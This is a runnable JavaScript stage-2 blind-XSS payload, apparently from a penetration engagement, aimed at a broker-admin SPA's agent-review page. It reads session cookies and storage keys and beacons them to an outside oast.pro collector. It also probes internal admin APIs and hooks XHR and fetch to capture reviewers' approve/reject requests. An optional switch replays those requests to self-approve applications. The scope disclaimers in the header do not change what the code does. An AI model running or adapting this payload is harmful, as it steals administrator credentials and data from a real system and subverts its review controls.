/* alphaX agent-review blind-XSS stage-2 target card (runnable)
 *
 * Context: the payload stored in the broker-api agent application `name` field
 * (POST /bapi/v1/agent/apply) renders in the vendor broker-admin SPA review panel
 * at route /agent/broker-audit (authId 6104, label 代理人审核).
 *
 * This file is what the ~105-char stored loader pulls into the reviewer's origin.
 * It is READ-ONLY against the admin plane. The single optional write rung
 * (self-approval replay) is marked WRITE and disabled by default.
 *
 * Placeholders:
 *   EXFIL   HTTPS collector, e.g. https://webhook.site/<token>  (or own TLS host)
 *   OWN_UIDS  engagement-owned applicant uid(s) (E/F and secondorder3 armed rows)
 *
 * Boundaries: own accounts only; no funds; no fake KYC; no third-party tenant
 * data; no staff-account modification beyond the read-only proof.
 */
(function () {
  'use strict';
  var EXFIL = 'https://dcd32ko8o80vma5v8sn08sbejcgcz63fr.oast.pro';
  var OWN_UIDS = ['4675195771099929041', '4782948553203592611']; // + armed rows from secondorder3
  var RESULT = [];

  function cookie(name) {
    var m = document.cookie.match(new RegExp('(?:^|;\\s*)' + name + '=([^;]*)'));
    return m ? decodeURIComponent(m[1]) : '';
  }
  function qs(o) {
    return Object.keys(o).map(function (k) {
      return encodeURIComponent(k) + '=' + encodeURIComponent(o[k] == null ? '' : String(o[k]));
    }).join('&');
  }
  function send(tag, data) {
    try {
      RESULT.push(tag);
      var u = EXFIL + '/c?' + qs({
        tag: tag,
        host: location.host,
        origin: location.origin,
        path: location.pathname,
        href: location.href,
        ua: navigator.userAgent,
        ref: document.referrer,
        port: location.port,
        d: typeof data === 'string' ? data.slice(0, 3500) : JSON.stringify(data).slice(0, 3500)
      });
      if (navigator.sendBeacon) { navigator.sendBeacon(u); }
      else { (new Image()).src = u; }
    } catch (e) {}
  }
  function authHeaders() {
    var h = { 'Content-Type': 'application/json;charset=UTF-8' };
    var t = cookie('c_token');
    if (t) { h['Authorization'] = 'Bearer ' + t; }
    return h;
  }
  function post(p, b) {
    return fetch(p, {
      method: 'POST',
      credentials: 'include',
      headers: authHeaders(),
      body: JSON.stringify(b || {})
    }).then(function (r) { return r.text(); });
  }
  function own(uid) {
    for (var i = 0; i < OWN_UIDS.length; i++) { if (String(uid).indexOf(OWN_UIDS[i]) > -1) { return true; } }
    return false;
  }

  /* 0. boot beacon: origin + cookie names + readable cookie values.
   *    auth_token is HttpOnly (invisible); c_token/login_key/user_id are JS-readable
   *    by design of the 2026 SPA (it reads c_token with document.cookie). */
  send('boot', {
    cookie_names: document.cookie.split(';').map(function (x) { return x.split('=')[0].trim(); }),
    c_token: cookie('c_token').slice(0, 600),
    login_key: cookie('login_key'),
    user_id: cookie('user_id'),
    ls: Object.keys(localStorage),
    ss: Object.keys(sessionStorage),
    origin_is_7504: location.port === '7504'
  });

  /* 1. EXACT FIRST FETCH after the beacon: tenant/boot identity.
   *    Source-proven verifyLogin=false route (BrokerController.java:106-107).
   *    Returns orgId, brokerName, apiDomain, functions, isRoot. Works pre-auth too. */
  post('/api/v1/broker/query/broker/info', {})
    .then(function (t) { send('broker_info', t); })
    .catch(function (e) { send('err_broker_info', String(e)); });

  /* 2. who am I (admin session identity; 2024 route, expect 200 with cookie or 401 JSON) */
  post('/api/v1/user/login_user_info', {})
    .then(function (t) { send('whoami', t); })
    .catch(function (e) { send('err_whoami', String(e)); });

  /* 3. learn the review list/detail API exactly from the page's own XHRs
   *    (no guessing: the review page has already fetched itself) */
  try {
    var res = performance.getEntriesByType('resource')
      .map(function (e) { return e.name; })
      .filter(function (n) { return n.indexOf('/api/') > -1; });
    send('page_xhrs', res.join('\n'));
  } catch (e) {}

  /* 4. capture the reviewer's approve/reject call exactly (URL + body) and replay
   *    ONLY when the body names an engagement-owned uid; WRITE is opt-in. */
  var WRITE_SELF_APPROVE = false;
  (function hook() {
    var OX = XMLHttpRequest.prototype.open, OS = XMLHttpRequest.prototype.send;
    XMLHttpRequest.prototype.open = function (m, u) {
      this.__m = m; this.__u = String(u);
      try { if (/agent|audit|verify|review|approve|reject/i.test(this.__u)) { send('xhr_open', this.__m + ' ' + this.__u); } } catch (e) {}
      return OX.apply(this, arguments);
    };
    XMLHttpRequest.prototype.send = function (b) {
      try {
        var body = b == null ? '' : String(b);
        if (/agent|audit|verify|review|approve|reject/i.test(this.__u || '')) {
          send('xhr_body', (this.__m || '') + ' ' + this.__u + '\n' + body.slice(0, 2500));
          if (WRITE_SELF_APPROVE && own(body)) {
            // Replay the exact captured request (own uid only), same credentials.
            post(this.__u, JSON.parse(body || '{}')).then(function (t) { send('replay', t.slice(0, 800)); });
          }
        }
      } catch (e) {}
      return OS.apply(this, arguments);
    };
    if (window.fetch) {
      var OF = window.fetch;
      window.fetch = function (a, b) {
        try {
          var u = (typeof a === 'string') ? a : ((a && a.url) || '');
          var m = (b && b.method) || (a && a.method) || 'GET';
          var body = (b && b.body) ? String(b.body) : '';
          if (/agent|audit|verify|review|approve|reject/i.test(u)) {
            send('fetch_call', m + ' ' + u + '\n' + body.slice(0, 2500));
            if (WRITE_SELF_APPROVE && own(body)) {
              return OF.call(window, u, { method: m, credentials: 'include', headers: authHeaders(), body: body })
                .then(function (r) { return r.text(); })
                .then(function (t) { send('replay', t.slice(0, 800)); return OF.apply(window, arguments); });
            }
          }
        } catch (e) {}
        return OF.apply(window, arguments);
      };
    }
  })();

  /* 5. known 2024 agent read routes (safe 404s if absent in the 2026 build) */
  post('/api/v1/agent/query/broker/agent/list', { page: 1, limit: 20 })
    .then(function (t) { send('agent_list', t); }).catch(function () {});
  post('/api/v1/agent/query/broker/user/list', { page: 1, limit: 20 })
    .then(function (t) { send('agent_user_list', t); }).catch(function () {});

  /* 6. internal-plane gate probe - ALWAYS run; do not infer from location.port.
   *    Tomcat initializes serverPort from the LOCAL connector port (7504) and only
   *    overrides it when the Host header carries a port or a trusted proxy supplies
   *    X-Forwarded-Port. So a same-origin HTTPS request may or may not satisfy the
   *    internal=true gate; the HTTP status of this probe is the oracle:
   *      HTTP 403 (empty)        -> gate CLOSED (serverPort != 7504)
   *      HTTP 200 + JSON code    -> gate OPEN (reached the internal handler)
   *    Both requests are source-proven read-only. */
  post('/api/v1/user/has_set_password_ok', { orgId: 0 })
    .then(function (t) {
      send('gate_probe', t);
      if (t && t.indexOf('"code"') > -1) {
        post('/api/v1/instance/broker_list', {})
          .then(function (t2) { send('broker_list', t2); }).catch(function () {});
      }
    })
    .catch(function (e) { send('gate_probe_err', String(e)); });

  /* 7. DOM map at fire time: locate our marker and report its ancestor chain,
   *    the cells containing it, and nearby buttons. This is the exact DOM mapping
   *    that the un-held broker-audit chunk would otherwise give statically. */
  try {
    var html = document.body.innerHTML;
    var i = html.indexOf('AXMRK');
    if (i > -1) {
      var el = document.body;
      var all = document.querySelectorAll('td,div,span,p');
      for (var k = 0; k < all.length; k++) {
        if ((all[k].textContent || '').indexOf('AXMRK') > -1) { el = all[k]; break; }
      }
      var chain = [];
      var n = el;
      while (n && n !== document.body && chain.length < 6) {
        chain.push(n.tagName + (n.className ? '.' + String(n.className).split(' ').join('.') : ''));
        n = n.parentElement;
      }
      var btns = [];
      var b = document.getElementsByTagName('button');
      for (var j = 0; j < b.length && btns.length < 12; j++) { btns.push((b[j].textContent || '').trim().slice(0, 24)); }
      send('dom', { chain: chain, buttons: btns, around: html.slice(Math.max(0, i - 600), i + 300) });
    } else {
      send('dom', { marker: 'absent' });
    }
  } catch (e) {}
})();
